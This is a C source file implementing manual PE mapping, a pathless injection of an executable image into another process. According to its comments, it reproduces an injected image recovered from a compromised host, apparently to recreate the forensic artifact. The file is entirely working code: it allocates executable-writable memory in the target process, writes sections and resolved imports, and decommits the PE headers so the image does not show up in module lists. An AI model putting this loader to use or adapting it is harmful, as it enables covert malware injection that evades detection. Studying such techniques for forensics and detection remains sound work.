/*
 * mapper.c — BlackBone-style manual PE mapper (pathless image injection).
 *
 * The recovered ARTIC host contained a manually mapped executable image at
 * 0x180000000: MEM_PRIVATE, PAGE_EXECUTE_READWRITE, no file path, not in the
 * PEB module list, with relocations applied and imports resolved. We
 * reproduce exactly that: allocate at the preferred base, copy sections,
 * apply base relocations and imports, and leave the header pages decommitted.
 */
#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "mapper.h"

static uint8_t* read_whole_file(const wchar_t* path, size_t* out_size) {
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return NULL;
    DWORD hi = 0;
    DWORD lo = GetFileSize(h, &hi);
    if (lo == INVALID_FILE_SIZE || hi != 0) {
        CloseHandle(h);
        return NULL;
    }
    uint8_t* buf = (uint8_t*)HeapAlloc(GetProcessHeap(), 0, lo);
    if (!buf) { CloseHandle(h); return NULL; }
    DWORD got = 0;
    if (!ReadFile(h, buf, lo, &got, NULL) || got != lo) {
        HeapFree(GetProcessHeap(), 0, buf);
        CloseHandle(h);
        return NULL;
    }
    CloseHandle(h);
    *out_size = lo;
    return buf;
}

/* apply IMAGE_BASE_RELOCATION (DIR64 entries) for base delta */
static int apply_relocations(uint8_t* image, size_t image_size, uint64_t delta) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    DWORD reloc_rva = nt->OptionalHeader.
        DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
    DWORD reloc_size = nt->OptionalHeader.
        DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
    if (!reloc_rva || !reloc_size)
        return 0; /* nothing to relocate */
    if (reloc_rva + reloc_size > image_size)
        return -1;
    uint8_t* end = image + reloc_rva + reloc_size;
    uint8_t* p = image + reloc_rva;
    while (p + sizeof(IMAGE_BASE_RELOCATION) <= end) {
        IMAGE_BASE_RELOCATION* blk = (IMAGE_BASE_RELOCATION*)p;
        if (blk->SizeOfBlock == 0)
            break;
        if (p + blk->SizeOfBlock > end)
            return -1;
        WORD* entries = (WORD*)(p + sizeof(IMAGE_BASE_RELOCATION));
        unsigned count = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
        for (unsigned i = 0; i < count; i++) {
            WORD type = entries[i] >> 12;
            WORD offs = entries[i] & 0xFFF;
            if (type == IMAGE_REL_BASED_DIR64) {
                DWORD rva = blk->VirtualAddress + offs;
                if (rva + 8 <= image_size)
                    *(uint64_t*)(image + rva) += delta;
            }
            /* other types: not needed for our x64 payload */
        }
        p += blk->SizeOfBlock;
    }
    return 0;
}

static DWORD import_rva_to_offset(IMAGE_NT_HEADERS* nt, DWORD rva) {
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD span = max(sec[i].Misc.VirtualSize, sec[i].SizeOfRawData);
        if (rva >= sec[i].VirtualAddress &&
            rva < sec[i].VirtualAddress + span)
            return sec[i].PointerToRawData + (rva - sec[i].VirtualAddress);
    }
    return rva;
}

static int apply_imports(HANDLE host, uint8_t* image, size_t image_size,
                         uint64_t base) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    DWORD rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (!rva) return 0;

    IMAGE_IMPORT_DESCRIPTOR* desc =
        (IMAGE_IMPORT_DESCRIPTOR*)(image + import_rva_to_offset(nt, rva));
    for (DWORD d = 0; desc[d].Name; d++) {
        if ((uint8_t*)(desc + d + 1) > image + image_size)
            return -1;
        const char* dll = (const char*)(image + import_rva_to_offset(nt, desc[d].Name));
        printf("[mapper] resolving imports from %s\n", dll);
        HMODULE mod = LoadLibraryA(dll);
        if (!mod) {
            printf("[mapper] LoadLibraryA(%s) failed (err=%lu)\n", dll, GetLastError());
            return -1;
        }
        DWORD lookup_rva = desc[d].OriginalFirstThunk ?
                           desc[d].OriginalFirstThunk : desc[d].FirstThunk;
        uint64_t* lookup = (uint64_t*)(image + import_rva_to_offset(nt, lookup_rva));
        for (DWORD i = 0; lookup[i]; i++) {
            if ((uint8_t*)(lookup + i + 1) > image + image_size)
                return -1;
            FARPROC fn = NULL;
            if (lookup[i] & IMAGE_ORDINAL_FLAG64) {
                fn = GetProcAddress(mod, (LPCSTR)(lookup[i] & 0xFFFF));
            } else {
                IMAGE_IMPORT_BY_NAME* ibn =
                    (IMAGE_IMPORT_BY_NAME*)(image + import_rva_to_offset(nt, (DWORD)lookup[i]));
                if ((uint8_t*)ibn > image + image_size)
                    return -1;
                fn = GetProcAddress(mod, ibn->Name);
            }
            if (!fn) {
                printf("[mapper] import %u from %s not found (err=%lu)\n",
                       i, dll, GetLastError());
                return -1;
            }
            uint64_t address = (uint64_t)(uintptr_t)fn;
            SIZE_T written = 0;
            if (!WriteProcessMemory(host,
                                    (LPVOID)(base + desc[d].FirstThunk + i * 8),
                                    &address, sizeof(address), &written) ||
                written != sizeof(address))
                return -1;
        }
    }
    return 0;
}

int robrun_manual_map(HANDLE host, const wchar_t* image_path,
                      robrun_mapped_image* out) {
    memset(out, 0, sizeof(*out));
    size_t file_size = 0;
    uint8_t* image = read_whole_file(image_path, &file_size);
    if (!image) {
        printf("[mapper] cannot read %ls (err=%lu)\n", image_path, GetLastError());
        return 1;
    }
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("[mapper] bad MZ\n");
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        printf("[mapper] bad PE (need PE32+)\n");
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }
    DWORD size_of_image = nt->OptionalHeader.SizeOfImage;
    DWORD size_of_headers = nt->OptionalHeader.SizeOfHeaders;
    uint64_t preferred = nt->OptionalHeader.ImageBase;
    out->entry_rva = nt->OptionalHeader.AddressOfEntryPoint;

    /* find the ".params" section RVA */
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".params", 8) == 0) {
            out->params_rva = sec[i].VirtualAddress;
            break;
        }
    }

    /* 1. allocate at the preferred base (0x180000000), like ARTIC's host */
    uint64_t base = preferred;
    LPVOID remote = VirtualAllocEx(host, (LPVOID)preferred, size_of_image,
                                   MEM_RESERVE | MEM_COMMIT,
                                   PAGE_EXECUTE_READWRITE);
    if (!remote) {
        /* fall back to any base + relocations */
        remote = VirtualAllocEx(host, NULL, size_of_image,
                                MEM_RESERVE | MEM_COMMIT,
                                PAGE_EXECUTE_READWRITE);
        if (!remote) {
            printf("[mapper] VirtualAllocEx failed (err=%lu)\n", GetLastError());
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
        base = (uint64_t)remote;
    }
    out->remote_base = base;

    if (base != preferred) {
        if (apply_relocations(image, file_size, base - preferred) != 0) {
            printf("[mapper] relocation failed\n");
            VirtualFreeEx(host, remote, 0, MEM_RELEASE);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
        printf("[mapper] relocations applied (base %p != preferred %p)\n",
               (void*)base, (void*)preferred);
    }

    /* 2. write sections only; the remote header span is decommitted below */
    SIZE_T written = 0;
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD va = sec[i].VirtualAddress;
        DWORD raw = sec[i].PointerToRawData;
        DWORD rawsz = sec[i].SizeOfRawData;
        if (rawsz == 0)
            continue;
        if (raw + rawsz > file_size) {
            printf("[mapper] section %u out of file bounds\n", i);
            VirtualFreeEx(host, remote, 0, MEM_RELEASE);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
        if (!WriteProcessMemory(host, (LPVOID)(base + va), image + raw,
                                rawsz, &written) || written != rawsz) {
            printf("[mapper] section %u write failed (err=%lu)\n", i, GetLastError());
            VirtualFreeEx(host, remote, 0, MEM_RELEASE);
            HeapFree(GetProcessHeap(), 0, image);
            return 1;
        }
    }

    if (apply_imports(host, image, file_size, base) != 0) {
        printf("[mapper] import resolution failed\n");
        VirtualFreeEx(host, remote, 0, MEM_RELEASE);
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }

    DWORD header_span = (size_of_headers + 0xFFF) & ~0xFFFu;
    if (header_span == 0) header_span = 0x1000;
    if (!VirtualFreeEx(host, remote, header_span, MEM_DECOMMIT)) {
        printf("[mapper] header decommit failed (err=%lu)\n", GetLastError());
        VirtualFreeEx(host, remote, 0, MEM_RELEASE);
        HeapFree(GetProcessHeap(), 0, image);
        return 1;
    }

    out->image = image;
    out->image_size = file_size;
    printf("[mapper] image mapped at 0x%llX (size 0x%X, entry RVA 0x%X, params RVA 0x%X)\n",
           (unsigned long long)base, size_of_image, out->entry_rva, out->params_rva);
    return 0;
}

int robrun_write_params(HANDLE host, const robrun_mapped_image* img,
                        const robrun_params* prm) {
    if (img->params_rva == 0) {
        printf("[mapper] image has no .params section\n");
        return 1;
    }
    SIZE_T written = 0;
    if (!WriteProcessMemory(host, (LPVOID)(img->remote_base + img->params_rva),
                            prm, sizeof(*prm), &written) ||
        written != sizeof(*prm)) {
        printf("[mapper] params write failed (err=%lu)\n", GetLastError());
        return 1;
    }
    return 0;
}

void robrun_unload_local(robrun_mapped_image* img) {
    if (img->image) {
        HeapFree(GetProcessHeap(), 0, img->image);
        img->image = NULL;
    }
}
